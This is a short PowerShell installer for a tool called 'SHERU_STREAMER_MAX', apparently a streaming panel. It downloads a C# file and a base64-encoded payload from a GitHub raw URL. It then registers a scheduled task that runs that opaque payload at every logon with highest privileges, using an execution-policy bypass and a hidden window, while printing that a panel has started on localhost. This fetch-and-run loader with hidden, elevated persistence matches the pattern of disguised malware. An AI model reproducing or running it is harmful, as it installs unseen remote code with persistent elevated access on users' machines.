$ErrorActionPreference = 'Stop'
$base = 'https://raw.githubusercontent.com/psbahubali3-coder/SHERU_STREAMER_MAX/main'
$dir = Join-Path $env:LOCALAPPDATA 'SHERU_STREAMER_MAX'
New-Item -ItemType Directory -Force -Path $dir | Out-Null
Invoke-WebRequest -Uri "$base/IntelSystemReport_HEAD_FAST.cs" -OutFile (Join-Path $dir 'IntelSystemReport_HEAD_FAST.cs') -UseBasicParsing
$b64 = (Invoke-WebRequest -Uri "$base/panel_payload.txt" -UseBasicParsing).Content.Trim()
[IO.File]::WriteAllText((Join-Path $dir 'panel_payload.txt'), $b64)
$act = New-ScheduledTaskAction -Execute 'powershell' -Argument "-NoP -EP Bypass -W Hidden -Enc $b64" -WorkingDirectory $dir
$trg = New-ScheduledTaskTrigger -AtLogOn
$prn = New-ScheduledTaskPrincipal -UserId $env:USERNAME -RunLevel Highest
Register-ScheduledTask -TaskName 'StreamerPanelMax' -Action $act -Trigger $trg -Principal $prn -Force | Start-ScheduledTask
Write-Output 'SHERU_STREAMER_MAX started on http://localhost:9000'
